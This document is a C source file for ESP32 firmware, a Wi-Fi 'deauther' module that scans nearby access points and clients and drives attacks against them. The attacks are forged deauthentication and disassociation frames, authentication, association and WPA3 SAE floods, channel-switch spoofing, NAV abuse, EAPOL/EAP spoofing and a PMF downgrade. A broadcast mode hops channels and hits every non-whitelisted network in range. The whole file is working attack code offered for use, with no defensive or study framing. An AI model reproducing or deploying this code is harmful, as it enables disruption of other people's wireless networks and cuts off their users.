#include <freertos/FreeRTOS.h>
#include <freertos/event_groups.h>
#include <esp_random.h>
#include <esp_log.h>
#include <esp_timer.h>
#include <rom/ets_sys.h>
#include <esp_timer.h>
#include "deauther.h"
#include "sniffer.h"
#include "utils.h"
#include "wifi_attacks.h"
#include "wifiMng.h"
#include "TaskManager.h"
#include "whitelist.h"


#define DEAUTHER_TASK_PRIO 5
// Syncronization times
#define CHANNEL_SWITCH_DELAY        10   // Channel switch assestment time
#define ATTACK_WINDOW               150  // RCO duration
#define SOFTAP_REST_TIME            500   // Home channel time
#define SINGLE_TARGET_ROOM          80
#define SCAN_INTERVAL_US            30000000 // 30 seconds
#define CLIENT_RSSI_THRESHOLD       -80
#define AP_RSSI_THRESHOLD           -85

static const char *TAG = "DEAUTHER";
static TaskHandle_t deauther_task_handle = NULL;
static EventGroupHandle_t deauther_evt = NULL;
#define DEAUTHER_EXIT_BIT (1 << 0)
static deauther_attack_type_t current_attack_type = DEAUTHER_ATTACK_DEAUTH_FRAME;

// Global variables
static uint8_t random_mac[6];
static const uint8_t broadcast_mac[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
static const uint8_t reason_code = 0x07;
static volatile bool deauther_running = false;


/**
 * @brief Helper function that executes the selected attack on a specific BSSID
 * Assumes the radio is already on the correct channel!
 */
static void execute_attack_on_target(const uint8_t *ap_bssid, const char *ap_ssid, uint8_t ap_channel, deauther_attack_type_t attack_type, const client_list_light_t *clients)
{
    bool clients_targeted = false;

    switch (attack_type) 
    {
        // --- ATTACCHI IBRIDI (Client Specifici -> Fallback Broadcast) ---
        case DEAUTHER_ATTACK_DEAUTH_FRAME:
        {
            if (clients->count > 0) {
                for (int c = 0; c < clients->count; c++) {
                    if (memcmp(clients->client[c].bssid, ap_bssid, 6) == 0 && clients->client[c].rssi >= CLIENT_RSSI_THRESHOLD && whitelist_has_mac_bytes(clients->client[c].bssid) == false) {
                        if (!wifi_mng_is_client_responsive(clients->client[c].mac)) {
                            continue; 
                        }
                        wifi_attack_deauth_basic(clients->client[c].mac, ap_bssid, reason_code);
                        clients_targeted = true;
                    }
                }
            }
            if(!clients_targeted) {
                for(int i = 0; i < 15; i++) {
                    wifi_attack_deauth_basic(NULL, ap_bssid, reason_code);
                }
            }
            break;
        }

        case DEAUTHER_ATTACK_DISASSOC_FRAME:
        {
            if (clients->count > 0) {
                for (int c = 0; c < clients->count; c++) {
                    if (memcmp(clients->client[c].bssid, ap_bssid, 6) == 0 && clients->client[c].rssi >= CLIENT_RSSI_THRESHOLD && whitelist_has_mac_bytes(clients->client[c].bssid) == false) {
                        if (!wifi_mng_is_client_responsive(clients->client[c].mac)) {
                            continue; 
                        }
                        wifi_attack_send_disassoc(ap_bssid, clients->client[c].mac, reason_code);
                        clients_targeted = true;
                    }
                }
            }
            if(!clients_targeted) {
                for(int i = 0; i < 15; i++) {
                    wifi_attack_send_disassoc(ap_bssid, broadcast_mac, reason_code);
                }
            }
            break;
        }

        case DEAUTHER_ATTACK_BROADCAST_FLOOD:
        {
            if (clients->count > 0) {
                for (int c = 0; c < clients->count; c++) {
                    if (memcmp(clients->client[c].bssid, ap_bssid, 6) == 0 && clients->client[c].rssi >= CLIENT_RSSI_THRESHOLD && whitelist_has_mac_bytes(clients->client[c].bssid) == false) {
                        if (!wifi_mng_is_client_responsive(clients->client[c].mac)) {
                            continue; 
                        }
                        wifi_attack_deauth_basic(clients->client[c].mac, ap_bssid, reason_code);
                        wifi_attack_send_disassoc(ap_bssid, clients->client[c].mac, reason_code);
                        clients_targeted = true;
                    }
                }
            }
            if(!clients_targeted) {
                for(int i = 0; i < 15; i++) {
                    wifi_attack_deauth_basic(NULL, ap_bssid, reason_code);
                    wifi_attack_send_disassoc(ap_bssid, broadcast_mac, reason_code);
                }
            }
            break;
        }

        // --- ATTACCHI BASATI SULL'AP ---
        case DEAUTHER_ATTACK_AUTH_FLOOD:
        {
            for(int i = 0; i < 15; i++) {
                wifi_attack_send_auth_frame(ap_bssid, random_mac);
            }
            break;
        }

        case DEAUTHER_ATTACK_ASSOC_FLOOD:
        {
            for(int i = 0; i < 15; i++) {
                wifi_attack_send_auth_frame(ap_bssid, random_mac);
                wifi_attack_send_assoc_req(ap_bssid, random_mac);
            }
            break;
        }

        case DEAUTHER_ATTACK_CSA_SPOOFING:
        {
            uint8_t new_chanel = getNextChannel(ap_channel);
            wifi_attack_send_csa_beacon(ap_bssid, ap_bssid, new_chanel); 
            break;
        }

        case DEAUTHER_ATTACK_BEACON_SPAM:
        {
            if (ap_ssid != NULL && strlen(ap_ssid) > 0) {
                for(int i = 0; i < 20; i++) {
                    wifi_attack_deauth_client_negative_tx_power(ap_bssid, ap_channel, ap_ssid);
                }
            }
            break;
        }

        case DEAUTHER_ATTACK_WPA3_SAE_FLOOD:
        {
            for(int i = 0; i < 20; i++) {
                wifi_attack_wpa3_sae_flood(ap_bssid);
            }
            break;
        }

        case DEAUTHER_ATTACK_NAV_ABUSE:
        {
            for(int i = 0; i < 20; i++) {
                wifi_attack_nav_abuse_qos_data_broadcast(ap_bssid);
            }
            break;
        }

        // --- ATTACCHI CLIENT-SPECIFIC ---
        case DEAUTHER_ATTACK_EAPOL_LOGOFF:
        case DEAUTHER_ATTACK_EAPOL_START:
        case DEAUTHER_ATTACK_EAP_FAILURE:
        case DEAUTHER_ATTACK_EAP_ID_SPAM:
        case DEAUTHER_ATTACK_HANDSHAKE_BLOCK:
        {
            if (clients->count > 0) 
            {
                for (uint8_t c = 0; c < clients->count; c++) 
                {
                    if (memcmp(clients->client[c].bssid, ap_bssid, 6) == 0 && clients->client[c].rssi >= CLIENT_RSSI_THRESHOLD && whitelist_has_mac_bytes(clients->client[c].bssid) == false) 
                    {
                        if (!wifi_mng_is_client_responsive(clients->client[c].mac)) {
                            continue; 
                        }

                        if (current_attack_type == DEAUTHER_ATTACK_EAPOL_LOGOFF)
                            wifi_attack_deauth_ap_eapol_logoff(clients->client[c].mac, ap_bssid);
                        
                        else if (current_attack_type == DEAUTHER_ATTACK_EAPOL_START)
                            wifi_attack_deauth_ap_eapol_start(clients->client[c].mac, ap_bssid);
                        
                        else if (current_attack_type == DEAUTHER_ATTACK_EAP_FAILURE)
                            wifi_attack_deauth_client_eap_failure(clients->client[c].mac, ap_bssid);
                        
                        else if (current_attack_type == DEAUTHER_ATTACK_EAP_ID_SPAM)
                            wifi_attack_deauth_client_eap_rounds(clients->client[c].mac, ap_bssid);
                        
                        else if (current_attack_type == DEAUTHER_ATTACK_HANDSHAKE_BLOCK)
                            wifi_attack_deauth_client_invalid_PMKID(clients->client[c].mac, ap_bssid);
                    }
                }
            }
            break;
        }

        case DEAUTHER_ATTACK_PMF_DOWNGRADE:
        {
            if (clients->count > 0) {
                for (int c = 0; c < clients->count; c++) {
                    if (memcmp(clients->client[c].bssid, ap_bssid, 6) == 0 && clients->client[c].rssi >= CLIENT_RSSI_THRESHOLD && whitelist_has_mac_bytes(clients->client[c].bssid) == false) {
                        if (!wifi_mng_is_client_responsive(clients->client[c].mac)) {
                            continue; 
                        }
                        for(int i = 0; i < 15; i++) {
                            // Inviamo Disassoc (per staccarlo) seguito da Assoc Req legacy
                            wifi_attack_send_disassoc(ap_bssid, clients->client[c].mac, reason_code);
                            // Spoofiamo il client che chiede di connettersi senza PMF
                            wifi_attack_send_assoc_req(ap_bssid, clients->client[c].mac);
                        }
                    }
                }
            }
            break;
        }

        default:
            wifi_attack_deauth_basic(NULL, ap_bssid, reason_code);
            break;
    }
}


void deauther_send_frames(const target_info_t *target, deauther_attack_type_t attack_type)
{
    if (target == NULL) return;

    client_list_light_t clients = {0};
    wifi_sniffer_get_clients_light(&clients);

    esp_fill_random(random_mac, sizeof(random_mac));
    random_mac[0] &= 0xFE;
    random_mac[0] |= 0x02;
    bool broadcast_target = isMacBroadcast(target->bssid);

    // --- MODALITÀ BROADCAST (Smart Hopping) ---
    if (broadcast_target)
    {
        aps_info_light_t aps = {0};
        esp_err_t ret = wifi_sniffer_get_aps_light(&aps);
        if (ret != ESP_OK || aps.count == 0) {
            return;
        }
        uint8_t target_channels[MAX_AP];
        uint8_t num_channels = 0;
        for (int i = 0; i < aps.count; i++)
        {
            if(!deauther_running) break;

            uint8_t ch = aps.ap[i].primary;
            int8_t rssi = aps.ap[i].rssi;
            /* Skip if rssi is too low or if the SSID is in the whitelist or the MAC is in the whitelist */
            if(rssi < AP_RSSI_THRESHOLD || whitelist_has_ssid((const char *)aps.ap[i].ssid) == true || whitelist_has_mac_bytes(aps.ap[i].bssid) == true) {
                continue;
            }

            /* channel 0 means channel hopping */
            if(target->channel == 0) {
                bool exists = false;
                for (int k = 0; k < num_channels; k++) {
                    if (target_channels[k] == ch) {
                        exists = true;
                        break;
                    }
                }
                if (!exists) {
                    target_channels[num_channels++] = ch;
                }
            }
            else {
                target_channels[0] = target->channel;
                num_channels = 1;
                break;
            }
        }

        for (uint8_t j = 0; j < num_channels; j++)
        {
            if(!deauther_running) break;

            uint8_t current_ch = target_channels[j];
            esp_err_t chret = wifi_set_temporary_channel(current_ch, ATTACK_WINDOW);
            if(chret != ESP_OK ) ESP_LOGI(TAG, "%s", esp_err_to_name(chret));
            vTaskDelay(pdMS_TO_TICKS(CHANNEL_SWITCH_DELAY));

            int64_t start_time = esp_timer_get_time();
            for (int i = 0; i < aps.count; i++)
            {
                /* Dont send frames to an AP with rssi lower than AP_RSSI_THRESHOLD  */
                if (aps.ap[i].primary == current_ch && aps.ap[i].rssi >= AP_RSSI_THRESHOLD && whitelist_has_ssid((const char *)aps.ap[i].ssid) == false && whitelist_has_mac_bytes(aps.ap[i].bssid) == false)
                {
                    // Burst di pacchetti
                    for(int k=0; k<15; k++) {
                        execute_attack_on_target(aps.ap[i].bssid, (const char*)aps.ap[i].ssid, current_ch, attack_type, &clients);
                    }
                }
                /* channel 0 means channel hopping */
                if((target->channel == 0)) {
                    if ((esp_timer_get_time() - start_time) / 1000 > (ATTACK_WINDOW - 20)) {
                        /* Need more time on this channel to send to all aps */
                        vTaskDelay(pdMS_TO_TICKS(SOFTAP_REST_TIME));
                        wifi_set_temporary_channel(current_ch, ATTACK_WINDOW);
                        vTaskDelay(pdMS_TO_TICKS(CHANNEL_SWITCH_DELAY));
                        start_time = esp_timer_get_time();
                    };
                }
            }
            /* channel 0 means channel hopping */
            if((target->channel == 0)) {
                int64_t elapsed = (esp_timer_get_time() - start_time) / 1000;
                if (elapsed < (ATTACK_WINDOW - CHANNEL_SWITCH_DELAY)) {
                    vTaskDelay(pdMS_TO_TICKS((ATTACK_WINDOW - CHANNEL_SWITCH_DELAY) - elapsed));
                }
                /* Wait some time to permit the AP to communicate on his own channel */
                vTaskDelay(pdMS_TO_TICKS(SOFTAP_REST_TIME));
            }
        }
    }
    // --- MODALITÀ SINGLE TARGET ---
    else
    {
        /* Force ROC Requesto to prevents reception of ACK when sending UNICAST frames */
        wifi_set_temporary_channel(target->channel, ATTACK_WINDOW);
        vTaskDelay(pdMS_TO_TICKS(CHANNEL_SWITCH_DELAY));
        execute_attack_on_target(target->bssid, (const char*)target->ssid, target->channel, attack_type, &clients);
    }
}


static void deauther_task(void *pvParameters)
{
    /* Get target information */
    target_info_t *target = target_get(TARGET_INFO_DEAUTHER);
    bool broadcast_target = isMacBroadcast(target->bssid);
    if(!broadcast_target)
    {
        wifi_sniffer_set_bssid_filter(target->bssid);
    }
    wifi_start_sniffing();
    /* Ensure channel hopping is not running */
    wifi_sniffer_stop_channel_hopping();

    /* First scan to fill APs list */
    wifi_sniffer_scan_fill_aps_fast();

    int64_t last_scan_time = esp_timer_get_time();

    while(deauther_running)
    {
        deauther_send_frames(target, current_attack_type);
        vTaskDelay(pdMS_TO_TICKS(SOFTAP_REST_TIME));

        /* Scan for APs */
        if (esp_timer_get_time() - last_scan_time > SCAN_INTERVAL_US)
        {
            if(broadcast_target) {
                wifi_sniffer_scan_fill_aps_fast();
            }
            last_scan_time = esp_timer_get_time();
        }
    }
    if(deauther_evt != NULL) {
        xEventGroupSetBits(deauther_evt, DEAUTHER_EXIT_BIT);
    }
    task_manager_unregister_current_task();
    vTaskDelete(NULL);
}


esp_err_t deauther_start(const target_info_t *deauth_target, deauther_attack_type_t attack_type)
{
    if(deauth_target == NULL) {
        ESP_LOGE(TAG, "deauth_target is null.");
        return ESP_ERR_INVALID_STATE;
    }

    if( deauther_task_handle != NULL ) {
        ESP_LOGW(TAG, "Deauth task already running, restarting with the new target.");
        deauther_stop();
    }

    bool broadcast_target = isMacBroadcast(deauth_target->bssid);

    /* Check for attacks that needs SSID only for single target attack */
    switch (attack_type)
    {
        case DEAUTHER_ATTACK_CSA_SPOOFING:
        case DEAUTHER_ATTACK_BEACON_SPAM:
            if(strlen((const char*)deauth_target->ssid) == 0 && !broadcast_target){
                return ESP_ERR_INVALID_ARG;
            }
            break;
        default:
            break;
    }

    if (deauther_evt == NULL) {
        deauther_evt = xEventGroupCreate();
        if (deauther_evt == NULL) {
            ESP_LOGE(TAG, "Failed to create event group for deauther task.");
            return ESP_ERR_NO_MEM;
        }
    }
    xEventGroupClearBits(deauther_evt, DEAUTHER_EXIT_BIT);

    current_attack_type = attack_type;
    deauther_running = true;
    target_set(deauth_target, TARGET_INFO_DEAUTHER);

    /* Switch channel */
    if(deauth_target->channel != 0){
        wifi_switch_ap_channel_csa(deauth_target->channel);
    }

    if(task_manager_create_task(deauther_task, "deauther_task", 6144, NULL, DEAUTHER_TASK_PRIO, &deauther_task_handle) != ESP_OK) {
        ESP_LOGE(TAG, "Failed to create deauther task.");
        return ESP_ERR_NO_MEM;
    }
    ESP_LOGI(TAG, "Deauth Attack Started.");

    return ESP_OK;
}


void deauther_stop(void)
{
    if (deauther_task_handle == NULL)
    {
        ESP_LOGW(TAG, "Deauther task is not running.");
        return;
    }

    deauther_running = false;
    
    if (deauther_evt != NULL) {
        xEventGroupWaitBits(deauther_evt, DEAUTHER_EXIT_BIT, pdTRUE, pdFALSE, portMAX_DELAY);
        vEventGroupDelete(deauther_evt);
        deauther_evt = NULL;
    }

    deauther_task_handle = NULL;
    wifi_stop_sniffing();
    wifi_reset_frame_counters();

    ESP_LOGI(TAG, "Deauth Attack Stopped.");
}


bool deauther_is_running(void)
{
    return deauther_running;
}


void deauther_set_attack_type(deauther_attack_type_t attack_type)
{
    current_attack_type = attack_type;
}


deauther_attack_type_t deauther_get_attack_type(void)
{
    return current_attack_type;
}